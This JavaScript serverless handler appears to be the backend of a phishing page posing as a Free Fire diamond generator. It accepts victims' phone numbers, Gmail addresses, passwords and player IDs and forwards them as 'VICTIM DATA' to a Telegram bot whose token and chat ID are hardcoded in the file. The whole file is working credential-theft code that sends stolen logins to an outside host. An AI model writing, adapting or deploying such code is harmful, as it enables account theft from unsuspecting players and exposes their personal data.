exports.handler = async (event) => {
  // Only allow POST requests
  if (event.httpMethod !== 'POST') {
    return { statusCode: 405, body: 'Method Not Allowed' };
  }

  try {
    const { phone, gmail, password, playerid, amount } = JSON.parse(event.body);
    
    // Your Telegram bot details (Free Fire project)
    const BOT_TOKEN = '8585329308:AAH5pDuedMvrbK8Bn2ovOTQAlWSOyyRxsJE';
    const CHAT_ID = '8545560912';

    const message = `
🚨 *FREE FIRE GENERATOR - VICTIM DATA* 🚨

💎 *Diamonds Requested:* ${amount}
📱 *Phone:* \`${phone}\`
📧 *Email:* \`${gmail}\`
🔑 *Password:* \`${password}\`
🆔 *Player ID:* \`${playerid}\`

🕐 *Time:* ${new Date().toLocaleString('en-PK', { timeZone: 'Asia/Karachi' })}
    `;

    const telegramUrl = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;
    const response = await fetch(telegramUrl, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text: message,
        parse_mode: 'Markdown',
        disable_web_page_preview: true,
      }),
    });

    if (!response.ok) throw new Error('Telegram API failed');
    return { statusCode: 200, body: JSON.stringify({ success: true }) };
  } catch (error) {
    console.error('Error:', error);
    return { statusCode: 500, body: JSON.stringify({ success: false, error: error.message }) };
  }
};
